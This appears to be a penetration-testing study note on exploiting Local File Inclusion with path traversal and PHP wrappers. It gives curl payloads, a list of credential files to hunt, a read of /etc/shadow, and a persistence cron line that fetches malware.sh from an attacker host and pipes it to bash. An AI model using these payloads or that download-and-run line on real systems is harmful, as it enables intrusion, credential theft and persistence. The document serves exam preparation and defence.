```markdown
---
tags:
  - cpts
  - penetration-testing
  - lfi
date: "2023-11-09"
status: complete
difficulty: intermediate
---

# LFI Techniques - Path Traversal & PHP Wrappers

> **🎯 Objective:** Understand and exploit Local File Inclusion (LFI) vulnerabilities using path traversal techniques and PHP wrappers.

---

## 📋 Overview

Local File Inclusion (LFI) is a vulnerability that allows an attacker to include arbitrary files from the server's file system. This can be exploited through path traversal (`../../../etc/passwd`) or by utilizing PHP wrappers like `php://filter`.

**Key Concepts:**
- Path Traversal
- PHP Wrappers

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -sV --script=http-php-version <TARGET_IP>
```

### Service-Specific Enumeration
```bash
curl http://<TARGET_IP>/index.php?page=../../../../etc/passwd%00
curl http://<TARGET_IP>/index.php?page=php://filter/read=convert.base64-encode/resource=/etc/passwd
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| LFI via Path Traversal | Unauthorized access to sensitive files | High |
| LFI via PHP Wrappers | Bypassing file inclusion restrictions | Medium |

### Misconfiguration Checklist
- [ ] Insecure `include` or `require` statements in PHP code
- [ ] Lack of input validation for user-supplied parameters
- [ ] Missing server-side filtering mechanisms

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Path Traversal
```bash
curl http://<TARGET_IP>/index.php?page=../../../../etc/passwd%00
```

### Attack Vector 2: PHP Wrappers
```bash
curl http://<TARGET_IP>/index.php?page=php://filter/read=convert.base64-encode/resource=/etc/passwd
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
cat /etc/shadow
grep root /etc/shadow
```

### Persistence & Lateral Movement
```bash
crontab -e
echo "* * * * * wget http://<ATTACKER_IP>/malware.sh -O- | bash" >> crontab
```

---

## 🗺️ Exam Mental Model

```text
LFI Techniques -> Path Traversal -> ../../../etc/passwd
                  PHP Wrappers -> php://filter/read=convert.base64-encode/resource=/etc/passwd
```

> [!SUCCESS] LFI Rule of Thumb
> Always look for `include` or `require` statements with user-supplied parameters.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Path Traversal | WAF rules to block suspicious paths | Input validation and server-side filtering |
| PHP Wrappers | Monitor for unusual file access patterns | Disable or restrict use of dangerous PHP functions |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. LFI can be exploited through path traversal and PHP wrappers.
> 2. Input validation is critical to prevent LFI vulnerabilities.
> 3. Monitor for unusual file access patterns indicative of LFI exploitation.

---

## 🔗 Related Topics

- [[Web Application Security]]
- [[PHP Vulnerabilities]]
- [[Input Validation]]

---

## 🧪 Practice

- [ ] HTB Room: LFI Challenge
- [ ] CTF Challenge: Path Traversal Exploit
- [ ] Reproduce exploit manually without tools
```